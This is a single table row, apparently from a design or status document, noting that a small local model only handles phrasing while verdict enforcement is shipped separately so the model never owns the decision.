| small local model phrasing | verdict enforcement shipped — the model never owns the decision |
